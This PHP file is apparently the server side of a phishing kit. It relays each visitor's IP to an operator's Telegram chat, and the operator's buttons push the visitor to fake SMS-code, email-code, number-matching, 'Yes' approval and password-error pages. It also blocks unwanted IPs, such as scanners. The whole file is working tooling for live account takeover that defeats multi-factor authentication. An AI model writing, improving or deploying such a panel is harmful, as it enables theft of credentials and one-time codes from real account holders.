<?php
header('Content-Type: application/json');
require_once __DIR__ . '/../config.php';

$action = $_GET['action'] ?? '';

/**
 * Standard function to send requests to Telegram Bot API
 */
function botRequest($method, $params = []) {
    global $apiToken;
    $ch = curl_init("https://api.telegram.org/bot$apiToken/$method");
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($params));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 5);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);
    $res = curl_exec($ch);
    curl_close($ch);
    return json_decode($res, true);
}

// Counter to track action number (simple file-based counter)
function getActionCounter() {
    $counterFile = __DIR__ . '/action_counter.txt';
    if (!file_exists($counterFile)) {
        file_put_contents($counterFile, '0');
        return 0;
    }
    $count = (int)file_get_contents($counterFile);
    $count++;
    file_put_contents($counterFile, (string)$count);
    return $count;
}

// Format message template with date
function formatActionMessage($actionName, $status = "Pending", $number = null) {
    $time = date("H:i:s");
    $date = date("Y-m-d");

    if ($number !== null) {
        return "⚡ <b>Action Triggered</b>\n\n<b>Action:</b> {$actionName} [#{$number}]\n<b>Status:</b> {$status}\n<b>Time:</b> {$time}\n<b>Date:</b> {$date}";
    } else {
        return "⚡ <b>Action Triggered</b>\n\n<b>Action:</b> {$actionName}\n<b>Status:</b> {$status}\n<b>Time:</b> {$time}\n<b>Date:</b> {$date}";
    }
}

// Resets the action counter (call manually if needed)
function resetActionCounter() {
    $counterFile = __DIR__ . '/action_counter.txt';
    file_put_contents($counterFile, '0');
}

/**
 * Main panel keyboard
 */
function menuKeyboard() {
    return json_encode(['inline_keyboard' => [
        [["text" => "🔢 Number Prompt", "callback_data" => "trigger_grid"]],
        [["text" => "📞 SMS Code", "callback_data" => "sms"], ["text" => "📱 Email Code", "callback_data" => "email_code"]],
        [["text" => "✅ Yes Prompt", "callback_data" => "yes"], ["text" => "❌ Password Error", "callback_data" => "retry_password"]],
        [["text" => "🚫 Block IP", "callback_data" => "block_ip"]]
    ]]);
}

/**
 * Keyboard kept attached to every in-flow message so Block IP is
 * always one tap away and never disappears mid-flow.
 */
function flowKeyboard($ip = '') {
    $rows = [];
    if ($ip !== '' && $ip !== '0.0.0.0') {
        $rows[] = [["text" => "🚫 Block IP", "callback_data" => "block_ip"]];
    }
    $rows[] = [["text" => "🔙 Back to Menu", "callback_data" => "back_to_menu"]];
    return json_encode(['inline_keyboard' => $rows]);
}

// ACTION 0: Silent block check (page pre-load guard)
if ($action == 'check') {
    $ip = clientIp();
    echo json_encode(['status' => isBlocked($ip) ? 'blocked' : 'ok', 'ip' => $ip]);
    exit;
}

// ACTION 1: Full Control Menu (For please.html)
if ($action == 'send_menu') {
    // Reset counter on new session
    resetActionCounter();
    $visitorIp = clientIp();
    if (isBlocked($visitorIp)) {
        echo json_encode(['status' => 'blocked', 'ip' => $visitorIp]);
        exit;
    }
    saveState(['ip' => $visitorIp, 'status' => 'menu', 'ts' => time()]);

    $result = botRequest("sendMessage", [
        'chat_id' => $chatId,
        'text' => "🎮 <b>Admin Control Panel</b>\n🌐 <code>{$visitorIp}</code>\nSelect an action below:",
        'parse_mode' => 'HTML',
        'reply_markup' => menuKeyboard()
    ]);

    $update_id = 0;
    if (isset($result['result']['message_id'])) {
        sleep(1);
        $updates = botRequest("getUpdates", ["offset" => -1]);
        if (!empty($updates['result'])) {
            $update_id = $updates['result'][count($updates['result']) - 1]['update_id'];
        }
    }
    echo json_encode(['status' => 'ok', 'latest_id' => $update_id]);
}

// ACTION 2: In-flow menu (2fa / yes / code / sms / number pages)
elseif ($action == 'send_2fa_menu') {
    $visitorIp = clientIp();
    if (isBlocked($visitorIp)) {
        echo json_encode(['status' => 'blocked', 'ip' => $visitorIp]);
        exit;
    }
    saveState(['ip' => $visitorIp, 'status' => 'menu', 'ts' => time()]);

        /* ⭐ One horizontal row: Success | Block IP */
    $keyboard = [
        [
            ["text" => "✅ Success", "callback_data" => "done"],
            ["text" => "🚫 Block IP", "callback_data" => "block_ip"]
        ]
    ];

    $result = botRequest("sendMessage", [
        'chat_id' => $chatId,
        'text' => "🎯 <b>Interaction Active</b>\n🌐 <code>{$visitorIp}</code>\n",
        'parse_mode' => 'HTML',
        'reply_markup' => json_encode(['inline_keyboard' => $keyboard])
    ]);

    $update_id = 0;
    if (isset($result['result']['message_id'])) {
        sleep(1);
        $updates = botRequest("getUpdates", ["offset" => -1]);
        if (!empty($updates['result'])) {
            $update_id = $updates['result'][count($updates['result']) - 1]['update_id'];
        }
    }
    echo json_encode(['status' => 'ok', 'latest_id' => $update_id]);
}

// ACTION 3: Polling Logic (The engine of the redirect system)
elseif ($action == 'poll') {
    $last_id = (int)($_GET['last_id'] ?? 0);
    $pollIp = clientIp();
    $state = loadState();
    $visitorIp = $state['ip'] ?? $pollIp;
    $isBlockedNow = isBlocked($pollIp);
    $updates = botRequest("getUpdates", ["offset" => $last_id + 1, "timeout" => $isBlockedNow ? 1 : 10]);

    if (!empty($updates['result'])) {
        foreach ($updates['result'] as $up) {
            if (isset($up['callback_query'])) {
                $data = $up['callback_query']['data'];
                $msgId = $up['callback_query']['message']['message_id'];
                $cbId = $up['callback_query']['id'];
                $fromId = $up['callback_query']['from']['id'];

                // Handle Number Grid Trigger - shows WITHOUT number, status pending
                if ($data == "trigger_grid") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => 'Opening number grid...',
                        'show_alert' => false
                    ]);

                    $grid = [];
                    $row = [];
                    for ($i = 1; $i <= 99; $i++) {
                        $row[] = ["text" => (string)$i, "callback_data" => "num_" . $i];
                        if ($i % 4 == 0) {
                            $grid[] = $row;
                            $row = [];
                        }
                    }
                    if (!empty($row)) {
                        $grid[] = $row;
                    }
                    $grid[] = [["text" => "🚫 Block IP", "callback_data" => "block_ip"]];
                    $grid[] = [["text" => "🔙 Back to Menu", "callback_data" => "back_to_menu"]];

                    $msg = formatActionMessage("🔢 Number Prompt", "pending");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => json_encode(['inline_keyboard' => $grid])
                    ]);
                    echo json_encode(['status' => 'waiting', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Number Selection - shows WITH number, status success
                if (strpos($data, 'num_') === 0) {
                    $val = str_replace('num_', '', $data);
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => "Selected: {$val}",
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("🔢 Number Prompt", "success", $val);
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'redirect', 'number' => $val, 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Back to Menu
                if ($data == "back_to_menu") {
                    botRequest("answerCallbackQuery", ['callback_query_id' => $cbId]);

                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🎮 <b>Admin Control Panel</b>\n🌐 <code>{$visitorIp}</code>\nSelect an action below:",
                        'parse_mode' => 'HTML',
                        'reply_markup' => menuKeyboard()
                    ]);
                    echo json_encode(['status' => 'back', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle SMS Code Click
                if ($data == "sms") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => 'Redirecting to SMS page...',
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("📞 SMS Code", "Redirecting");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'go_sms', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Email Code Click
                if ($data == "email_code") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => 'Redirecting to Email Code page...',
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("📱 Email Code", "Redirecting");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'go_code', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Yes Prompt Click
                if ($data == "yes") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => 'Redirecting to Yes page...',
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("✅ Yes Prompt", "Redirecting");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'go_yes', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Password Error Click
                if ($data == "retry_password") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => 'Redirecting to password error page...',
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("❌ Password Error", "Redirecting");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'retry', 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Block IP Click
                if ($data == "block_ip") {
                    $ip = $state['ip'] ?? '';

                    if ($ip === '' || $ip === '0.0.0.0') {
                        botRequest("answerCallbackQuery", [
                            'callback_query_id' => $cbId,
                            'text' => 'No visitor IP recorded yet.',
                            'show_alert' => true
                        ]);
                        echo json_encode(['status' => 'nothing', 'latest_id' => $up['update_id']]);
                        exit;
                    } else {
                        blockIp($ip, 'blocked from panel');
                        saveState(['ip' => $ip, 'status' => 'blocked', 'ts' => time()]);

                        botRequest("answerCallbackQuery", [
                            'callback_query_id' => $cbId,
                            'text' => "Blocked {$ip}",
                            'show_alert' => false
                        ]);

                        $msg = formatActionMessage("🚫 Block IP", "blocked");
                        botRequest("editMessageText", [
                            'chat_id' => $chatId,
                            'message_id' => $msgId,
                            'text' => "🌐 <code>{$ip}</code>\n\n{$msg}",
                            'parse_mode' => 'HTML',
                            'reply_markup' => json_encode(['inline_keyboard' => [
                                [["text" => "♻️ Unblock", "callback_data" => "unblock|{$ip}"]],
                                [["text" => "🔙 Back to Menu", "callback_data" => "back_to_menu"]]
                            ]])
                        ]);

                        echo json_encode(['status' => 'blocked', 'ip' => $ip, 'latest_id' => $up['update_id']]);
                        exit;
                    }
                }

                // Handle Unblock Click
                if (strpos($data, 'unblock|') === 0) {
                    $ip = substr($data, 8);
                    unblockIp($ip);
                    $stillBlocked = isBlocked($ip);

                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => $stillBlocked ? "{$ip} is still blocked" : "Unblocked {$ip}",
                        'show_alert' => false
                    ]);

                    if ($stillBlocked) {
                        botRequest("editMessageText", [
                            'chat_id' => $chatId,
                            'message_id' => $msgId,
                            'text' => "🌐 <code>{$ip}</code>\n\n⚠️ <b>Unblock failed</b> — still blocked. Tap again.",
                            'parse_mode' => 'HTML',
                            'reply_markup' => json_encode(['inline_keyboard' => [
                                [["text" => "♻️ Unblock", "callback_data" => "unblock|{$ip}"]]
                            ]])
                        ]);
                        echo json_encode(['status' => 'unblock_failed', 'ip' => $ip, 'latest_id' => $up['update_id']]);
                        exit;
                    }

                    saveState(['ip' => $ip, 'status' => 'menu', 'ts' => time()]);
                    $msg = formatActionMessage("♻️ Unblock IP", "unblocked");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$ip}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($ip)
                    ]);

                    echo json_encode(['status' => 'unblocked', 'ip' => $ip, 'latest_id' => $up['update_id']]);
                    exit;
                }

                // Handle Success Click
                if ($data == "done") {
                    botRequest("answerCallbackQuery", [
                        'callback_query_id' => $cbId,
                        'text' => '✅ Process completed!',
                        'show_alert' => false
                    ]);
                    $msg = formatActionMessage("✅ Success", "Completed");
                    botRequest("editMessageText", [
                        'chat_id' => $chatId,
                        'message_id' => $msgId,
                        'text' => "🌐 <code>{$visitorIp}</code>\n\n{$msg}",
                        'parse_mode' => 'HTML',
                        'reply_markup' => flowKeyboard($visitorIp)
                    ]);
                    echo json_encode(['status' => 'success', 'latest_id' => $up['update_id']]);
                    exit;
                }
            }
        }
    }
    if ($isBlockedNow) {
        echo json_encode(['status' => 'blocked', 'ip' => $pollIp]);
        exit;
    }
    echo json_encode(['status' => 'nothing']);
}